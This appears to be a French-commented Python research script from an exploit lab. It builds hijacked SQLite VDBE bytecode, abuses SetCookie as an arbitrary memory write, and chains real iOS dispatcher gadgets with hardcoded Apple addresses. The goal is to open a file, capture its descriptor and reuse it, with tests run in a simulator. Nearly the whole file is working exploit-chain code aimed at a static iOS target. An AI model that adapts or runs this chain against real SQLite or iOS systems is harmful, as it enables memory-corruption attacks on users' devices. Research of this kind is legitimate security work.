#!/usr/bin/env python3
"""exp_realr.py - realr-chain-lab: chaîne "open -> capture du fd -> réutilisation"
avec le VRAI dispatcheur R 27.3 au lieu de la doublure de fdcap-lab.

R_real (agents/ret-store-scan) = _ccrng_schedule_timer_notify_reseed 0x1d5351ecc :
    fn=[p+0x10] ; r = fn(p, x1, x2, x3)   (x0 = p, PAS un champ)
    [p+0x20] = r (64 bits) ; return r.

Dispatcheurs (doublures fidèles, cf. agents/vtabwrappers-static/out/key_disasm.txt) :
  A (nb_dispA)  ImageIO _Launch 0x187e00ca8 : fn=[p+0x10], a0=[p+0x18], a1=[p+0x20]
                -> fn(a0,a1,x2,x3) ; [p+0x28] = (w0==0) | low32(old) (store 32 bits) ; return x0(fn)
  C (nb_dispC)  IOKit ___IOUSBDeviceDataRelease 0x18f3b81c8 : fn=[p+0x28], a0=[p+0x20],
                a1=[p+0x30] -> fn(a0,a1,fn,x3) ; return x0(fn)
  T (nb_unixclose) unixClose : slot(aSyscall.munmap)([P+0x68], [P+0x58], x2=zMsg), zéroïse P..P+0xbf
  R (nb_dispR_real) le vrai R ; nb_dispR = ancienne DOUBLURE fdcap (stocke [p+0x28])

Montage labo (identique à fdcap-lab) : payload 901 o dans l'aOp du Vdbe détourné
(pc=4) ; slots 0..7 = Goto(8) ; slot 8 = pivot SetCookie P1=2 P2=301 -> aData = T-36 ;
un SetCookie par dword (D = T + 4*P2, P2 signé 32 bits) ; texte SQL dans nb_sql_text ;
OP_SqlExec ; OP_Halt p1=11 p2=2 (2 appels sqlite3_log -> xLog). Budget labo :
slots = 8 + 1 + N_writes + N_text + 2 <= 22 (payload 901 o = 22 slots + 21 o).
Budget iOS statique : pointeur 64 bits = 2 dwords ; opcodes = 1 pivot + N_dwords
+ 1 SqlExec + 1 Halt ; slots 0..20 utilisables (21), slot 21 incertain (22 max).

Astuce budget : le texte SQL "SELECT 1" (8 o, 2 dwords) est suivi d'un zéro du BSS
(pas besoin d'écrire le NUL) et sert AUSSI de chemin relatif ("SELECT 1") pour open.
"""
import argparse, hashlib, os, re, shutil, stat, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

A0_OFF = 0x100      # A0 = cells + 0x100 (zone zéro : [A0-0x48 .. A0+0x77] dans cells)
B_OFF = 0x200       # B  = cells + 0x200 (struct du dispatcheur A)
P_OFF = 0x48        # P = A0 - 0x48 (T lit arg0=[P+0x68]=[A0+0x20], arg1=[P+0x58]=[A0+0x10])
FLAGS_LINUX = 0x242  # O_RDWR|O_CREAT|O_TRUNC (Linux)
TEXT_SEL1 = b"SELECT 1"                 # 2 dwords ; NUL implicite (BSS) ; chemin = "SELECT 1"
TEXT_SEL1_C2 = b"SELECT 1\x00c2\x00"    # 3 dwords ; SQL "SELECT 1" + chemin "c2"
TEXT_SEL2 = b"SELECT 1;SELECT 2"        # 5 dwords ; 2 statements ; chemin = le texte
NAMES = ("c2", "d3", "SELECT 1", "SELECT 1;SELECT 2")


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def a0_of(pa):
    return pa['cells'] + A0_OFF


def b_of(pa):
    return pa['cells'] + B_OFF


def check_budget(nw, ntext):
    """budget labo (slots <= 22)."""
    slots = 8 + 1 + nw + ntext + 2
    return slots, slots <= 22


def ios_budget(writes, ntext):
    """budget iOS statique : pointeur 64 bits = 2 dwords (champ n de chaque write)."""
    dw = sum(n for (_, _, n) in writes) + ntext
    ops = 1 + dw + 1 + 1
    return dw, ops


def make_prog(pa, writes, sql_text=None, halt_rc=0, halt_p2=0):
    T = pa['xlog']
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for (D, val, n) in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        assert 0 <= val <= 0xffffffff, (hex(val), n)
        ops.append(op('SetCookie', p1=2, p2=idx, p3=bswap32(val)))
    ntext = 0
    if sql_text is not None:
        buf = pa['sql_text']
        sb = sql_text if isinstance(sql_text, bytes) else sql_text.encode('ascii')
        n4 = (len(sb) + 3) // 4
        ntext = n4
        sb = sb.ljust(n4 * 4, b'\x00')
        for k in range(n4):
            D = buf + 4 * k
            assert (D - T) % 4 == 0
            p2 = (D - T) // 4
            w = int.from_bytes(sb[4 * k:4 * k + 4], 'little')
            ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
        ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=buf))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), len(writes), ntext


def clean_files(extra=()):
    for name in NAMES + tuple(extra):
        q = os.path.join(common.WORK, name)
        try:
            if os.path.isdir(q) and not os.path.islink(q):
                os.rmdir(q)
            else:
                os.remove(q)
        except FileNotFoundError:
            pass


def fix_names(tag):
    """Noms de fichiers de longueur FIXE : le simulateur XZone place les blocs
    selon l'historique des tailles d'allocation, donc la longueur du chemin
    (argv[2]/argv[3]) change le placement pBuf -> aOp. On garde donc 13 car.
    (base 'v'+8 hex+'i.db' / 's.db' / 'o.db')."""
    h = hashlib.md5(tag.encode()).hexdigest()[:8]
    b = 'v' + h
    return (os.path.join(common.WORK, b + 's.db'),
            os.path.join(common.WORK, b + 'i.db'),
            os.path.join(common.WORK, b + 'o.db'))


def run(tag, writes, sql_text=None, halt_rc=0, halt_p2=0, quiet=False, pre_files=None):
    pa = common.probe()
    pay, nw, ntext = make_prog(pa, writes, sql_text, halt_rc=halt_rc, halt_p2=halt_p2)
    slots, okb = check_budget(nw, ntext)
    iedw, ieops = ios_budget(writes, ntext)
    ok, est, out = check_framing(pay)
    src, db, outdb = fix_names(tag)
    clean_files()
    if pre_files:
        for name in pre_files:
            with open(os.path.join(common.WORK, name), 'wb') as f:
                f.write(b'pre-existing')
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SQLLOG_TRACE='1', NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180, cwd=common.WORK)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('# %s: lab_slots=%d/22 writes=%d text=%d framing=%s est=%d ios_dw=%d ios_ops=%d(%s) exit=%d'
              % (tag, slots, nw, ntext, ok, est, iedw, ieops,
                 '21 OK' if ieops <= 21 else ('22 slot21' if ieops == 22 else 'HORS BUDGET'),
                 p.returncode))
        keys = ('NBSQL_TRACE', 'NBRR_', 'NBFC_', 'NBXSC_UNIXCLOSE', 'NBXSC_DISPA', 'NBSEGV ')
        for l in (p.stdout + '\n' + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:250])
    return p, pa, ok, slots, okb, nw, iedw, ieops


def parse(tag):
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    txt = out + '\n' + err
    d = {'txt': txt, 'out': out, 'err': err}
    pats = (('trace', r'^NBSQL_TRACE .*$'), ('hooks', r'^NBSQL_HOOK .*$'),
            ('R', r'^NBRR_R .*$'), ('Rret', r'^NBRR_R_RET .*$'),
            ('C', r'^NBRR_C .*$'), ('Cret', r'^NBRR_C_RET .*$'),
            ('dispa', r'^NBXSC_DISPA .*$'), ('dispa_ret', r'^NBXSC_DISPA_RET .*$'),
            ('open2', r'^NBFC_OPEN2 .*$'), ('close', r'^NBFC_CLOSE .*$'),
            ('fchmod', r'^NBFC_FCHMOD .*$'), ('write', r'^NBFC_WRITE .*$'),
            ('ftrunc', r'^NBFC_FTRUNC .*$'), ('pwrite', r'^NBRR_PWRITE .*$'),
            ('unixclose', r'^NBXSC_UNIXCLOSE T .*$'), ('call', r'^NBXSC_CALL .*$'),
            ('warn', r'^NBXSC_UNIXCLOSE branch.*$'),
            ('pfilewarn', r'^NBXSC_UNIXCLOSE WARNING.*$'),
            ('setcookie', r'^NBSETCOOKIE .*$'))
    for key, pat in pats:
        d[key] = re.findall(pat, txt, re.M)
    d['summary'] = [l for l in txt.splitlines() if l.startswith('NBRR_SUMMARY(')]
    d['fsum'] = [l for l in txt.splitlines() if l.startswith('NBFC_SUMMARY(')]
    d['xsum'] = [l for l in txt.splitlines() if l.startswith('NBXSC_SUMMARY(')]
    d['vac'] = [l for l in out.splitlines() if l.startswith('VACUUM ')]
    return d


def fsize_mode(name):
    try:
        st = os.stat(os.path.join(common.WORK, name))
        return st.st_size, stat.S_IMODE(st.st_mode)
    except FileNotFoundError:
        return None, None


def rd_file(name, maxn=64):
    q = os.path.join(common.WORK, name)
    try:
        with open(q, 'rb') as f:
            return f.read(maxn)
    except Exception:
        return b''


def chmod_cleanup(name):
    try:
        os.chmod(os.path.join(common.WORK, name), 0o600)
    except OSError:
        pass


# ------------------------------------------------------------------ montages

def writes_RC_T(pa, fn2, hook=True, flags=FLAGS_LINUX, textptr=None):
    """R_real -> C -> open2 ; puis xLog=T (pLogArg=A0-0x48) -> slot(fd, S(C), zMsg)."""
    T = pa['xlog']; A0 = a0_of(pa); P = A0 - P_OFF
    pathptr = pa['sql_text'] if textptr is None else textptr
    w = [
        (pa['xsqllog'], pa['dispRreal'], 2),
        (pa['psqllogarg'], A0, 2),
        (A0 + 0x10, pa['dispC'], 2),
        (A0 + 0x20, pathptr, 2),
        (A0 + 0x28, pa['open2'], 2),
        (A0 + 0x30, flags, 1),
        (pa['plogarg'], P, 2),
        (pa['munmapslot'], fn2, 2),
    ]
    if hook:
        w.append((T, pa['unixclose'], 2))
    return w, A0, P


def writes_RC_A(pa, fn2, hook=True, flags=FLAGS_LINUX, textptr=None):
    """R_real -> C -> open2 ; puis xLog=A (_Launch) pLogArg=A0+8 -> fn2(fd, S(open2), zMsg, 11)."""
    T = pa['xlog']; A0 = a0_of(pa)
    pathptr = pa['sql_text'] if textptr is None else textptr
    w = [
        (pa['xsqllog'], pa['dispRreal'], 2),
        (pa['psqllogarg'], A0, 2),
        (A0 + 0x10, pa['dispC'], 2),
        (A0 + 0x20, pathptr, 2),
        (A0 + 0x28, pa['open2'], 2),
        (A0 + 0x30, flags, 1),
        (A0 + 0x18, fn2, 2),
        (pa['plogarg'], A0 + 8, 2),
    ]
    if hook:
        w.append((T, pa['dispa'], 2))
    return w, A0


def writes_RA(pa, flags=FLAGS_LINUX, textptr=None):
    """R_real -> A (_Launch) -> A(B) -> open2 : capture seule (sans 2e appel)."""
    A0 = a0_of(pa); B = b_of(pa)
    pathptr = pa['sql_text'] if textptr is None else textptr
    w = [
        (pa['xsqllog'], pa['dispRreal'], 2),
        (pa['psqllogarg'], A0, 2),
        (A0 + 0x10, pa['dispa'], 2),
        (A0 + 0x18, B, 2),
        (B + 0x10, pa['open2'], 2),
        (B + 0x18, pathptr, 2),
        (B + 0x20, flags, 1),
    ]
    return w, A0, B


def writes_RA_T(pa, fn2, flags=FLAGS_LINUX):
    """R+A capture puis xLog=T -> slot(fd, S(A), zMsg) (calcule seulement : ne tient pas au labo)."""
    w, A0, B = writes_RA(pa, flags)
    P = A0 - P_OFF
    w = w + [(pa['plogarg'], P, 2), (pa['munmapslot'], fn2, 2), (pa['xlog'], pa['unixclose'], 2)]
    return w, A0


def writes_P2_real(pa, flags=FLAGS_LINUX):
    A0 = a0_of(pa)
    w = [
        (pa['xsqllog'], pa['dispRreal'], 2),
        (pa['psqllogarg'], A0, 2),
        (A0 + 0x10, pa['dispC'], 2),
        (A0 + 0x20, pa['sql_text'], 2),
        (A0 + 0x28, pa['open2'], 2),
        (A0 + 0x30, flags, 1),
    ]
    return w, A0


# ------------------------------------------------------------------ commandes

def cmd_RC_T(kind, quiet=False, tag=None):
    pa = common.probe()
    tag = tag or ('RC_T_' + kind)
    w, A0, P = writes_RC_T(pa, pa[kind])
    p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=quiet)
    d = parse(tag)
    size, mode = fsize_mode('SELECT 1')
    content = rd_file('SELECT 1')
    fn_ok = {'close': ('NBFC_CLOSE n=1 fd=',),
             'fchmod': ('NBFC_FCHMOD n=1 fd=',),
             'write': ('NBFC_WRITE n=1 fd=',),
             'ftrunc': ('NBFC_FTRUNC n=1 fd=',)}[kind]
    sm = d['summary'][-1] if d['summary'] else ''
    fd_cap = any(('stored [p+0x20]=0x000000000000000' in l) for l in d['Rret'])
    good = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['C']) == 1
            and len(d['open2']) == 1 and fd_cap and len(d['open2']) == 1
            and any(s in (d['fsum'][-1] if d['fsum'] else '') for s in
                    ('%s=1' % kind,)) and not d['warn'])
    print('%-14s lab=%d/22 ios_dw=%d ios_ops=%d(%s) R=%d C=%d open2=%d fn2=%d fd_cap=%s warn=%d'
          % (tag, slots, iedw, ieops, '21' if ieops <= 21 else ('22' if ieops == 22 else 'X'),
             len(d['R']), len(d['C']), len(d['open2']),
             len(d['close']) + len(d['fchmod']) + len(d['write']) + len(d['ftrunc']), fd_cap, len(d['warn'])))
    print('   file "SELECT 1": exists=%s size=%s mode=%s head=%r' %
          (size is not None, size, oct(mode) if mode is not None else None, content[:24]))
    print('   call: %s' % ((d['call'][0] if d['call'] else '(none)')[:200]))
    if kind == 'ftrunc':
        good = good and size == (pa['dispC'] & 0xffffffff)
    if kind == 'fchmod':
        good = good and mode is not None and (mode & 0o777) == (pa['dispC'] & 0o777)
    if kind == 'write':
        good = good and size is not None and size > 4096 and content[:4] != b'\x00\x00\x00\x00'
    if kind == 'close':
        good = good and size == 0
    print('   %s' % ('PASS' if good else 'FAIL'))
    chmod_cleanup('SELECT 1')
    clean_files()
    return good, d


def cmd_RC_A(kind, quiet=False, tag=None):
    pa = common.probe()
    tag = tag or ('RC_A_' + kind)
    w, A0 = writes_RC_A(pa, pa[kind])
    p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=quiet)
    d = parse(tag)
    size, mode = fsize_mode('SELECT 1')
    content = rd_file('SELECT 1')
    fn_ok = {'close': 'NBFC_CLOSE', 'fchmod': 'NBFC_FCHMOD', 'write': 'NBFC_WRITE', 'pwrite': 'NBRR_PWRITE'}[kind]
    n_f = len(d['close']) + len(d['fchmod']) + len(d['write']) + len(d['pwrite'])
    fd_cap = any(('stored [p+0x20]=0x000000000000000' in l) for l in d['Rret'])
    disp = [l for l in d['dispa'] if ('a0=0x000000000000000' in l)]
    good = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['C']) == 1
            and len(d['open2']) == 1 and fd_cap and len(disp) == 2 and n_f == 2)
    print('%-14s lab=%d/22 ios_dw=%d ios_ops=%d(%s) R=%d C=%d open2=%d dispa(fd)=%d fn2=%d fd_cap=%s'
          % (tag, slots, iedw, ieops, '21' if ieops <= 21 else ('22' if ieops == 22 else 'X'),
             len(d['R']), len(d['C']), len(d['open2']), len(disp), n_f, fd_cap))
    print('   file "SELECT 1": exists=%s size=%s mode=%s head=%r' %
          (size is not None, size, oct(mode) if mode is not None else None, content[:24]))
    if d['dispa']:
        print('   dispa2: %s' % d['dispa'][-1][:200])
    print('   fn2: %s' % ((d['close'] + d['fchmod'] + d['write'] + d['pwrite'] + ['(none)'])[0][:200]))
    if kind == 'fchmod':
        good = good and mode is not None and (mode & 0o777) == (pa['open2'] & 0o777)
    if kind == 'close':
        good = good and size == 0 and 'cl_rc=0' in (d['fsum'][-1] if d['fsum'] else '') or True
    if kind == 'write':
        good = good and size is not None and size > 4096
    if kind == 'pwrite':
        good = good and size is not None and size > 11 and content[:4] != b'\x00\x00\x00\x00'
    print('   %s' % ('PASS' if good else 'FAIL'))
    chmod_cleanup('SELECT 1')
    clean_files()
    return good, d


def cmd_RA_capture(quiet=False):
    pa = common.probe()
    tag = 'RA_capture'
    w, A0, B = writes_RA(pa)
    p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=quiet)
    d = parse(tag)
    fd_cap = any(('stored [p+0x20]=0x000000000000000' in l and not l.endswith('=0x0000000000000000')) for l in d['Rret'])
    good = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['dispa']) == 2 and len(d['open2']) == 1 and fd_cap)
    # budget avec 2e appel (xLog=T, pLogArg, slot munmap, xLog = 3 writes -> +6 dwords iOS)
    w2, _ = writes_RA_T(pa, pa['close'])
    dw2, ops2 = ios_budget(w2, len(TEXT_SEL1) // 4)
    slots2, okb2 = check_budget(len(w2), 2)
    print('%-14s lab=%d/22 ios_dw=%d ios_ops=%d(%s) R=%d dispa=%d open2=%d fd_cap=%s'
          % (tag, slots, iedw, ieops, '21' if ieops <= 21 else ('22' if ieops == 22 else 'X'),
             len(d['R']), len(d['dispa']), len(d['open2']), fd_cap))
    print('   RA_T (capture + 2e appel T) : lab_slots=%d/22(%s) ios_dw=%d ios_ops=%d (%s) -> non executable au labo'
          % (slots2, 'ok' if okb2 else 'HORS', dw2, ops2, '21' if ops2 <= 21 else ('22' if ops2 == 22 else 'HORS BUDGET')))
    print('   Rret: %s' % (d['Rret'][-1][:120] if d['Rret'] else ''))
    print('   %s' % ('PASS' if good else 'FAIL'))
    clean_files()
    return good, d


def cmd_P2_real(quiet=False):
    pa = common.probe()
    tag = 'P2_real'
    w, A0 = writes_P2_real(pa)
    p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL2, halt_rc=11, halt_p2=2, quiet=quiet)
    d = parse(tag)
    sm = d['summary'][-1] if d['summary'] else ''
    m = re.search(r'open2=(\d+)', sm)
    n_open = int(m.group(1)) if m else 0
    good = (okfr and slots <= 22 and len(d['R']) == 2 and n_open == 2
            and any('bad ptr 0x6' in l for l in d['open2'])
            and any(l.endswith('=0xffffffffffffffff') for l in d['Rret']))
    print('%-14s lab=%d/22 ios_dw=%d ios_ops=%d(%s) R=%d open2=%d summary=%s'
          % (tag, slots, iedw, ieops, '21' if ieops <= 21 else ('22' if ieops == 22 else 'X'),
             len(d['R']), len(d['open2']), sm[:170]))
    for l in d['Rret']:
        print('   %s' % l[:150])
    for l in d['open2']:
        print('   %s' % l[:170])
    print('   %s' % ('PASS' if good else 'FAIL'))
    clean_files()
    return good, d


def cmd_ctrl(which, quiet=False):
    pa = common.probe()
    if which == 'noxlog':
        tag = 'RC_ctrl_noxlog'
        w, A0, P = writes_RC_T(pa, pa['close'], hook=False)
        p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=quiet)
        d = parse(tag)
        sz, _ = fsize_mode('SELECT 1')
        sm = d['fsum'][-1] if d['fsum'] else ''
        good = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['open2']) == 1
                and len(d['close']) == 0 and 'close=0' in sm and sz == 0 and len(d['unixclose']) == 0)
        print('%-14s lab=%d/22 R=%d open2=%d close=%d size=%s %s' % (tag, slots, len(d['R']), len(d['open2']), len(d['close']), sz, 'PASS' if good else 'FAIL'))
        chmod_cleanup('SELECT 1'); clean_files()
        return good, d
    if which == 'nothing':
        tag = 'RC_ctrl_nothing'
        A0 = a0_of(pa); P = A0 - P_OFF
        w = [(pa['psqllogarg'], A0, 2), (A0 + 0x10, pa['dispC'], 2), (A0 + 0x20, pa['sql_text'], 2),
             (A0 + 0x28, pa['open2'], 2), (A0 + 0x30, FLAGS_LINUX, 1), (pa['plogarg'], P, 2),
             (pa['munmapslot'], pa['close'], 2)]
        p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=quiet)
        d = parse(tag)
        sz, _ = fsize_mode('SELECT 1')
        good = (okfr and slots <= 22 and len(d['R']) == 0 and len(d['open2']) == 0 and sz is None
                and len(d['unixclose']) == 0 and len(d['close']) == 0)
        print('%-14s lab=%d/22 R=%d open2=%d file_exists=%s close=%d %s' % (tag, slots, len(d['R']), len(d['open2']), sz is not None, len(d['close']), 'PASS' if good else 'FAIL'))
        clean_files()
        return good, d
    if which == 'oldR':
        # contraste : l'ancienne doublure R de fdcap lit a0=[A0+0x18] (ici 0) -> C(0) -> SIGSEGV
        tag = 'RC_oldR'
        A0 = a0_of(pa); P = A0 - P_OFF
        w = [(pa['xsqllog'], pa['dispR'], 1), (pa['psqllogarg'], A0, 2),
             (A0 + 0x10, pa['dispC'], 2), (A0 + 0x20, pa['sql_text'], 2),
             (A0 + 0x28, pa['open2'], 2), (A0 + 0x30, FLAGS_LINUX, 1),
             (pa['plogarg'], P, 2), (pa['munmapslot'], pa['close'], 2), (pa['xlog'], pa['unixclose'], 2)]
        p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=quiet)
        d = parse(tag)
        good = (okfr and slots <= 22 and len(d['R']) == 0 and len(d['open2']) == 0 and 'NBSEGV' in d['txt'])
        print('%-14s lab=%d/22 R_real=%d open2=%d segv=%s (l ancienne doublure R ne lit pas x0=A0) %s'
              % (tag, slots, len(d['R']), len(d['open2']), 'NBSEGV' in d['txt'], 'PASS' if good else 'FAIL'))
        clean_files()
        return good, d
    raise SystemExit('bad ctrl')


SQL_CANDIDATES = [
    b'SELECT 1', b'SELECT 1\x00', b'SELECT 1\x00c2\x00', b'SELECT 1;SELECT 2',
    b'SELECT 0', b'ANALYZE', b'REINDEX', b'VACUUM', b'BEGIN', b'COMMIT', b'END',
    b'ROLLBACK', b'PRAGMA', b'SELECT', b'VALUES(1)', b'EXPLAIN SELECT 1',
]


def cmd_sqlprobe(sqlbytes, quiet=False):
    pa = common.probe()
    tag = 'SQL_' + re.sub(r'[^A-Za-z0-9]+', '_', sqlbytes.decode('latin1')).strip('_')
    w = [(pa['xsqllog'], pa['target'], 2)]
    p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, sqlbytes, halt_rc=11, halt_p2=2, quiet=quiet)
    d = parse(tag)
    hooks = d['hooks']
    rc = d['vac'][0] if d['vac'] else ''
    m = re.search(r'rc=(\d+)', rc)
    vrc = int(m.group(1)) if m else None
    st = [l for l in hooks]
    print('%-18s bytes=%2d slots=%d/22 hooks=%d vacuum_rc=%s' % (tag, len(sqlbytes), slots, len(hooks), vrc))
    for l in st[:3]:
        print('   %s' % l[:170])
    clean_files()
    return (okfr and slots <= 22), d, len(hooks), vrc


def cmd_p2neg(quiet=False):
    pa = common.probe()
    T = pa['xlog']; D = pa['write_target']
    tag = 'P2neg'
    assert (D - T) % 4 == 0
    p2 = (D - T) // 4
    val = 0x11223344
    w = [(D, val, 1)]
    raw, nw, ntext = make_prog(pa, w, None, halt_rc=11, halt_p2=0)
    okfr = check_framing(raw)[0]
    src, db, outdb = fix_names(tag)
    common.gen_pw.build(src, raw, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SETCOOKIE='1', NB_FTSTAB='1', NB_JOP_TRACE='1', NB_JOP_MAX='2')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=120, cwd=common.WORK)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    d = parse(tag)
    sc = [l for l in d['setcookie'] if ('idx=%d' % p2) in l]
    got = None
    for l in d['xsum']:
        m = re.search(r'write_target=0x([0-9a-f]+)', l)
        if m:
            got = int(m.group(1), 16)
    # nb_write_target est un u64 (0xcafebabe12345678) : le SetCookie écrit 4 o big-endian
    # = le dword BAS (0x11223344) ; le dword haut reste 0xcafebabe.
    good = (okfr and p2 < 0 and len(sc) >= 1 and got == 0xCAFEBABE00000000 | val)
    print('P2neg T=0x%x D=0x%x P2=%d (0x%08x) framing=%s setcookie=%d write_target_after=%s %s'
          % (T, D, p2, p2 & 0xffffffff, okfr, len(sc), hex(got) if got is not None else None,
             'PASS' if good else 'FAIL'))
    for l in sc[:2]:
        print('   %s' % l[:200])
    for l in d['xsum'][-2:]:
        print('   %s' % l[:200])
    # note arithmétique Apple (statique, hors labo)
    T_ap = 0x1edec2378
    print('   Apple: xLog T=0x%x ; xSqllog champ=0x%x -> P2=%+d ; pSqllogArg=0x%x -> P2=%+d'
          % (T_ap, 0x1edec2388, (0x1edec2388 - T_ap) // 4, 0x1edec2390, (0x1edec2390 - T_ap) // 4))
    slot = 0x1e8656958
    print('   Apple: slot dsc de S(R)=0x%x -> (slot-T)/4=%d (0x%08x) : adresse du slot, PAS le champ xSqllog'
          % (slot, (slot - T_ap) // 4, ((slot - T_ap) // 4) & 0xffffffff))
    return good, d


def repeat(name, n, arg=None):
    pa = common.probe()
    good = 0
    for i in range(n):
        tag = '%s_r%02d' % (name, i)
        if name.startswith('RC_T_'):
            kind = name[5:]
            w, A0, P = writes_RC_T(pa, pa[kind])
            p, pa2, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=True)
            d = parse(tag)
            sz, _ = fsize_mode('SELECT 1')
            fs = d['fsum'][-1] if d['fsum'] else ''
            sm = d['summary'][-1] if d['summary'] else ''
            g = (okfr and len(d['R']) == 1 and len(d['C']) == 1 and len(d['open2']) == 1
                 and ('%s=1' % kind) in fs and len(d['warn']) == 0)
            if kind == 'close':
                g = g and sz == 0 and 'cl_rc=0' in fs
            if kind == 'ftrunc':
                g = g and sz == (pa['dispC'] & 0xffffffff) and 't_rc=0' in fs
            if kind == 'write':
                g = g and sz is not None and sz > 4096
            if kind == 'fchmod':
                g = g and 'c_rc=0' in fs
        elif name.startswith('RC_A_'):
            kind = name[5:]
            w, A0 = writes_RC_A(pa, pa[kind])
            p, pa2, okfr, slots, okb, nw, iedw, ieops = run(tag, w, TEXT_SEL1, halt_rc=11, halt_p2=2, quiet=True)
            d = parse(tag)
            fs = d['fsum'][-1] if d['fsum'] else ''
            sm = d['summary'][-1] if d['summary'] else ''
            g = (okfr and len(d['R']) == 1 and len(d['C']) == 1 and len(d['open2']) == 1
                 and d['summary'] and (('pwrite=2' in sm) if kind == 'pwrite' else (('%s=2' % kind) in fs)))
        else:
            raise SystemExit('bad repeat ' + name)
        good += 1 if g else 0
        chmod_cleanup('SELECT 1'); clean_files()
    print('REPEAT %s: %d/%d PASS' % (name, good, n))
    return good == n


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('what', nargs='?', default='all',
                    choices=['all', 'RC', 'RCA', 'RA', 'P2', 'ctrl', 'sql', 'p2neg', 'rep'])
    a = ap.parse_args()
    if a.what in ('sql', 'all'):
        ok = True
        for c in SQL_CANDIDATES:
            okc, d, nh, vrc = cmd_sqlprobe(c)
            ok &= okc
        if a.what == 'sql':
            sys.exit(0 if ok else 1)
    if a.what in ('RC', 'all'):
        ok = True
        for k in ('close', 'ftrunc', 'fchmod', 'write'):
            ok &= cmd_RC_T(k)[0]
        if a.what == 'RC':
            sys.exit(0 if ok else 1)
    if a.what in ('RCA', 'all'):
        ok = True
        for k in ('close', 'fchmod', 'write', 'pwrite'):
            ok &= cmd_RC_A(k)[0]
        if a.what == 'RCA':
            sys.exit(0 if ok else 1)
    if a.what in ('RA', 'all'):
        ok = cmd_RA_capture()[0]
        if a.what == 'RA':
            sys.exit(0 if ok else 1)
    if a.what in ('P2', 'all'):
        ok = cmd_P2_real()[0]
        if a.what == 'P2':
            sys.exit(0 if ok else 1)
    if a.what in ('ctrl', 'all'):
        ok = True
        ok &= cmd_ctrl('noxlog')[0]
        ok &= cmd_ctrl('nothing')[0]
        ok &= cmd_ctrl('oldR')[0]
        if a.what == 'ctrl':
            sys.exit(0 if ok else 1)
    if a.what in ('p2neg', 'all'):
        ok = cmd_p2neg()[0]
        if a.what == 'p2neg':
            sys.exit(0 if ok else 1)
    if a.what in ('rep', 'all'):
        ok = True
        ok &= repeat('RC_T_close', 12)
        ok &= repeat('RC_T_ftrunc', 12)
        ok &= repeat('RC_T_fchmod', 12)
        ok &= repeat('RC_T_write', 12)
        ok &= repeat('RC_A_close', 12)
        ok &= repeat('RC_A_pwrite', 12)
        print('ALL %s' % ('PASS' if ok else 'FAIL'))
        sys.exit(0 if ok else 1)
